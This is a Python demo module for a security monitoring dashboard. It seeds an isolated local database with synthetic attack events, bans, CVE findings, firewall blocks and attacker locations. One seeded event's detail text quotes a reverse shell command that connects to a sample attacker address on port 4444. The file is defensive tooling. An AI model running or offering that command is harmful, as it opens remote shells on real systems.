"""Demo mode — seed a throwaway DB with realistic synthetic data and serve the
dashboard, so anyone can see what secwatch looks like populated without pointing it
at real logs.

    python -m secwatch.demo        # seeds ./data/demo.db and serves on 127.0.0.1:8931

Nothing here touches a real deployment: it uses a separate demo DB, binds loopback,
and runs with auth off (loopback is exempt from the exposure guard). The threat map
gets 24h of synthetic firewall blocks and IDS alerts with built-in locations, so it
draws offline: no GeoIP download, no firewall, no UDP port opened.
"""
import logging
import random
import time

from . import config, db

log = logging.getLogger("secwatch.demo")

_DEVICES = ["demo-core", "demo-edge", "demo-app"]

# (offset_seconds_ago, ip, rule, severity, host, path, detail, count, device)
_EVENTS = [
    (30, "45.148.10.7", "secret_probe", "high", "app.demo", "/.env",
     "probe for secret file /.env", 1, "demo-edge"),
    (120, "45.148.10.7", "scan", "info", "app.demo", "/wp-login.php",
     "path scanning (12 unique 404s)", 12, "demo-edge"),
    (300, "193.32.162.44", "login_bruteforce", "high", "app.demo", "/api/login",
     "42 failed logins in 60s", 42, "demo-core"),
    (900, "5.188.206.130", "cred_stuff", "high", "app.demo", "/api/login",
     "credential stuffing across 30 accounts", 30, "demo-core"),
    (1800, "141.98.11.9", "flood", "medium", "app.demo", "/",
     "request flood: 640 req/min", 640, "demo-edge"),
    (2400, "10.10.0.55", "privileged_access", "high", "internal.demo", "/admin",
     "internal host hit /admin (403)", 3, "demo-app"),
    (3600, "185.220.101.4", "webshell_dropped", "high", "app.demo",
     "/var/www/app/upload/x.php", "new .php dropped in web dir", 1, "demo-core"),
    (5400, "192.99.4.21", "ssh_brute", "high", "", "", "SSH brute force (88 fails)", 88, "demo-app"),
    (7200, "45.148.10.7", "reverse_shell", "high", "", "",
     "bash -i >& /dev/tcp/45.148.10.7/4444 detected", 1, "demo-edge"),
    (9000, "77.75.230.11", "crawler", "info", "app.demo", "/products", "aggressive crawl", 210, "demo-core"),
]

# (ip, rule, reason, ttl_hours, banned_by)
_BANS = [
    ("45.148.10.7", "secret_probe", "probed /.env then dropped a reverse shell", 24, "cluster:demo-edge"),
    ("193.32.162.44", "login_bruteforce", "42 failed logins in 60s", 24, "auto"),
    ("5.188.206.130", "cred_stuff", "credential stuffing", 24, "auto"),
    ("192.99.4.21", "ssh_brute", "SSH brute force", 48, "cluster:demo-app"),
    ("203.0.113.77", "community", "community blocklist (18 reporters)", 72, "community"),
]

# (cve, image, pkg, installed, fixed, severity, in_kev)
_VULNS = [
    ("CVE-2026-31431", "host: Ubuntu 24.04", "linux-headers", "6.8.0-100", "6.8.0-117", "HIGH", 1),
    ("CVE-2025-52104", "app.demo:latest", "openssl", "3.0.2", "3.0.13", "CRITICAL", 0),
    ("CVE-2025-40910", "app.demo:latest", "zlib1g", "1.2.11", "1.2.13", "HIGH", 0),
    ("CVE-2024-99120", "redis:7", "libc6", "2.35", "2.35-0ubuntu3.7", "HIGH", 0),
]


# Threat map. Each demo attacker carries its own location, so the map draws offline
# with no GeoIP download, and a generic provider label rather than a real network's
# name. (ip, cc, country, city, lat, lon, provider, activity 1-9)
_ATTACKERS = [
    ("45.148.10.7", "NL", "Netherlands", "Amsterdam", 52.37, 4.90, "Hosting provider", 9),
    ("193.32.162.44", "RO", "Romania", "Bucharest", 44.43, 26.10, "VPS provider", 6),
    ("5.188.206.130", "RU", "Russia", "Saint Petersburg", 59.94, 30.31, "Hosting provider", 8),
    ("141.98.11.9", "LT", "Lithuania", "Vilnius", 54.69, 25.28, "VPS provider", 5),
    ("185.220.101.4", "DE", "Germany", "Frankfurt", 50.11, 8.68, "Tor exit", 4),
    ("192.99.4.21", "CA", "Canada", "Montreal", 45.50, -73.57, "Cloud provider", 4),
    ("77.75.230.11", "CZ", "Czechia", "Prague", 50.08, 14.44, "Hosting provider", 3),
    ("61.177.172.140", "CN", "China", "Shanghai", 31.23, 121.47, "Residential ISP", 9),
    ("122.224.40.18", "CN", "China", "Hangzhou", 30.27, 120.15, "Residential ISP", 7),
    ("167.94.138.120", "US", "United States", "Ashburn", 39.04, -77.49, "Scanner network", 8),
    ("104.248.53.21", "US", "United States", "San Francisco", 37.77, -122.42, "Cloud provider", 5),
    ("45.79.181.94", "US", "United States", "Dallas", 32.78, -96.80, "Cloud provider", 4),
    ("177.54.150.63", "BR", "Brazil", "São Paulo", -23.55, -46.63, "Residential ISP", 6),
    ("103.143.248.87", "IN", "India", "Mumbai", 19.08, 72.88, "Hosting provider", 6),
    ("14.162.146.38", "VN", "Vietnam", "Hanoi", 21.03, 105.85, "Residential ISP", 6),
    ("121.169.75.12", "KR", "South Korea", "Seoul", 37.57, 126.98, "Residential ISP", 5),
    ("36.237.97.144", "TW", "Taiwan", "Taipei", 25.03, 121.57, "Residential ISP", 4),
    ("159.89.199.111", "SG", "Singapore", "Singapore", 1.35, 103.82, "Cloud provider", 4),
    ("45.192.106.89", "HK", "Hong Kong", "Hong Kong", 22.32, 114.17, "Hosting provider", 5),
    ("103.165.218.190", "ID", "Indonesia", "Jakarta", -6.21, 106.85, "Hosting provider", 4),
    ("78.186.58.150", "TR", "Türkiye", "Istanbul", 41.01, 28.98, "Residential ISP", 4),
    ("5.160.218.23", "IR", "Iran", "Tehran", 35.69, 51.39, "Hosting provider", 3),
    ("91.240.118.172", "UA", "Ukraine", "Kyiv", 50.45, 30.52, "Hosting provider", 4),
    ("185.243.5.111", "PL", "Poland", "Warsaw", 52.23, 21.01, "VPS provider", 3),
    ("178.62.71.240", "GB", "United Kingdom", "London", 51.51, -0.13, "Cloud provider", 3),
    ("51.15.193.44", "FR", "France", "Paris", 48.86, 2.35, "Cloud provider", 3),
    ("94.156.64.112", "BG", "Bulgaria", "Sofia", 42.70, 23.32, "VPS provider", 5),
    ("102.165.48.77", "ZA", "South Africa", "Johannesburg", -26.20, 28.05, "Hosting provider", 2),
    ("105.112.191.25", "NG", "Nigeria", "Lagos", 6.52, 3.38, "Mobile carrier", 2),
    ("41.38.201.90", "EG", "Egypt", "Cairo", 30.04, 31.24, "Residential ISP", 2),
    ("190.104.143.31", "AR", "Argentina", "Buenos Aires", -34.60, -58.38, "Residential ISP", 2),
    ("187.188.15.222", "MX", "Mexico", "Mexico City", 19.43, -99.13, "Residential ISP", 3),
    ("139.59.226.63", "AU", "Australia", "Sydney", -33.87, 151.21, "Cloud provider", 2),
    ("133.18.200.4", "JP", "Japan", "Tokyo", 35.68, 139.69, "Hosting provider", 3),
    ("171.6.233.19", "TH", "Thailand", "Bangkok", 13.76, 100.50, "Residential ISP", 3),
    ("39.42.191.200", "PK", "Pakistan", "Karachi", 24.86, 67.01, "Mobile carrier", 2),
]
_GEO = {ip: {"cc": cc, "country": country, "city": city, "lat": lat, "lon": lon, "org": org}
        for ip, cc, country, city, lat, lon, org, _ in _ATTACKERS}
_PORTS = [(23, "tcp", 9), (22, "tcp", 8), (445, "tcp", 6), (3389, "tcp", 5), (8080, "tcp", 4),
          (5900, "tcp", 3), (1433, "tcp", 3), (3306, "tcp", 3), (6379, "tcp", 2),
          (2375, "tcp", 2), (8443, "tcp", 2), (5555, "tcp", 2), (5060, "udp", 2),
          (123, "udp", 1), (1900, "udp", 1)]
_WAN, _SERVER = "198.51.100.7", "10.0.0.20"
# (seconds_ago, ip, signature, priority, port): one priority-2 alert in the last
# hour, so the demo shows the threat level reacting; the rest is older or noise.
_IDS = [
    (1200, "5.188.206.130", "ET SCAN Suspicious inbound to mySQL port 3306 (Potentially Bad Traffic)", 2, 3306),
    (2900, "61.177.172.140", "(http_inspect) NO CONTENT-LENGTH OR TRANSFER-ENCODING IN HTTP RESPONSE (Unknown Traffic)", 3, 80),
    (5400, "45.148.10.7", "ET SCAN Zmap User-Agent (Inbound) (Detection of a Network Scan)", 2, 443),
    (14000, "193.32.162.44", "ET WEB_SERVER WEB-PHP phpinfo access (Information Leak)", 2, 443),
    (40000, "78.186.58.150", "ET SCAN MS Terminal Server Traffic on Non-standard Port (Attempted Information Leak)", 2, 8443),
    (60000, "121.169.75.12", "(http_inspect) INVALID CONTENT-LENGTH OR CHUNK SIZE (Unknown Traffic)", 3, 80),
    (75000, "185.220.101.4", "ET TOR Known Tor Exit Node Traffic group 12 (Misc Attack)", 2, 443),
]


def geo(ip):
    """Location for a demo address, so the map draws without a GeoIP database."""
    return dict(_GEO.get(ip, {}))


def _seed_firewall(conn, now):
    """24h of WAN blocks from the demo attackers, plus a few IDS alerts.
    Deterministic, so screenshots come out the same every run."""
    rng = random.Random(7)
    ports = [(p, proto) for p, proto, w in _PORTS for _ in range(w)]
    blocks = 0
    for hour in range(24):
        for ip, *_, activity in _ATTACKERS:
            if rng.random() > min(0.95, 0.3 + activity * 0.07):
                continue
            for _ in range(rng.randint(1, activity)):
                dport, proto = rng.choice(ports)
                conn.execute("INSERT INTO fw_events(ts,kind,src,dst,sport,dport,proto,iface,"
                             "sensor,count) VALUES(?,?,?,?,?,?,?,?,?,?)",
                             (now - hour * 3600 - rng.uniform(0, 3600), "block", ip, _WAN,
                              rng.randint(1024, 65535), dport, proto, "wan", "demo-firewall",
                              rng.randint(1, 4)))
                blocks += 1
    for ago, ip, sig, prio, port in _IDS:
        conn.execute("INSERT INTO fw_events(ts,kind,src,dst,sport,dport,proto,sig,priority,"
                     "sensor,count) VALUES(?,?,?,?,?,?,?,?,?,?,?)",
                     (now - ago, "ids", ip, _SERVER, rng.randint(1024, 65535), port, "tcp",
                      sig, prio, "demo-firewall", 1))
    return blocks


def _offline_map():
    """Demo only: draw the map from the built-in locations above (no GeoIP
    download) and show a connected firewall feed without opening a UDP port."""
    from . import fwlog, geoip
    geoip.lookup = geo
    geoip.status = lambda: {"city": {"type": "demo locations"}, "asn": {"type": "demo locations"},
                            "attribution": "", "auto_update": False}
    fwlog.stats = lambda: dict(fwlog.STATS, enabled=True, listening=True,
                               listen="0.0.0.0:5514 (demo)")
    config.GEOIP_AUTO_UPDATE = False
    config.MAP_HOME_LAT, config.MAP_HOME_LON, config.MAP_HOME_LABEL = 41.88, -87.63, "Home"


def seed(conn, now=None):
    """Insert the synthetic dataset. Idempotent-ish (safe to re-run)."""
    now = now or time.time()
    for d in _DEVICES:
        conn.execute("INSERT OR REPLACE INTO devices(device,first_seen,last_seen,is_self) "
                     "VALUES(?,?,?,?)", (d, now - 86400, now - 20, 1 if d == "demo-core" else 0))
    for off, ip, rule, sev, host, path, detail, count, device in _EVENTS:
        conn.execute("INSERT INTO events(ts,ip,rule,severity,host,path,ua,detail,count,device) "
                     "VALUES(?,?,?,?,?,?,?,?,?,?)",
                     (now - off, ip, rule, sev, host, path, "Mozilla/5.0 (demo)",
                      detail, count, device))
    # per-minute traffic for the sparklines (last 2h, a couple of noisy IPs)
    base_min = int(now // 60)
    for m in range(120):
        minute = base_min - m
        req = 30 + (m * 7) % 90
        conn.execute("INSERT OR REPLACE INTO traffic(minute,requests,s4xx,s5xx) VALUES(?,?,?,?)",
                     (minute, req, req // 5, req // 40))
        for ip in ("45.148.10.7", "141.98.11.9"):
            conn.execute("INSERT OR REPLACE INTO ip_minute(minute,ip,requests,s4xx) VALUES(?,?,?,?)",
                         (minute, ip, (m * 3) % 40, (m * 2) % 20))
    for ip, rule, reason, ttl, by in _BANS:
        conn.execute("INSERT OR REPLACE INTO bans(ip,rule,reason,created,expires,banned_by) "
                     "VALUES(?,?,?,?,?,?)", (ip, rule, reason, now - 600, now + ttl * 3600, by))
    for cve, image, pkg, inst, fixed, sev, kev in _VULNS:
        conn.execute("INSERT OR REPLACE INTO vulnerabilities"
                     "(cve,image,pkg,installed,fixed,severity,in_kev,title,first_seen,last_seen) "
                     "VALUES(?,?,?,?,?,?,?,?,?,?)",
                     (cve, image, pkg, inst, fixed, sev, kev, f"{pkg} {sev} vulnerability",
                      now - 3600, now))
    blocks = _seed_firewall(conn, now)
    conn.commit()
    return {"events": len(_EVENTS), "bans": len(_BANS), "vulns": len(_VULNS),
            "fw_blocks": blocks, "fw_ids": len(_IDS)}


def main():
    logging.basicConfig(level=logging.INFO, format="%(asctime)s %(name)s %(levelname)s %(message)s")
    # isolate: separate DB, loopback bind, no auth (loopback is guard-exempt)
    config.DB_PATH = config.DB_PATH.parent / "demo.db"
    config.LISTEN_HOST = "127.0.0.1"
    config.AUTH_ENABLED = False
    config.CVE_SCAN = False          # don't kick off a real scan in demo mode
    config.LLM_ANALYSIS = False
    config.CROWD_ENABLED = False     # keep the demo to exactly the seeded data —
    config.CLUSTER_ENABLED = False   # no live crowd pulls / cluster gossip mixing in
    config.LOG_SOURCES = []          # never tail a real access log in demo mode
    config.MODE = "core"             # CRITICAL: no host collectors (ssh/process/host/
                                     # kern watchers) — they'd write REAL host events
                                     # (your IP, hostnames) into the demo DB.
    config.BAN_ACTUATOR = "none"     # CRITICAL: never write the real Traefik/nftables
    config.AUTOBAN = False           # ban file — the seeded demo bans would clobber it.
    config.FWLOG_ENABLED = False     # never bind the real syslog port; the map uses
    _offline_map()                   # seeded blocks and built-in demo locations
    try:
        config.DB_PATH.unlink()      # fresh DB each run so nothing real lingers
    except OSError:
        pass
    conn = db.connect()
    counts = seed(conn)
    conn.close()
    import uvicorn
    log.info("demo data seeded (%s). Open http://127.0.0.1:%d/", counts, config.LISTEN_PORT)
    uvicorn.run("secwatch.web:app", host="127.0.0.1", port=config.LISTEN_PORT, log_level="warning")


if __name__ == "__main__":
    main()
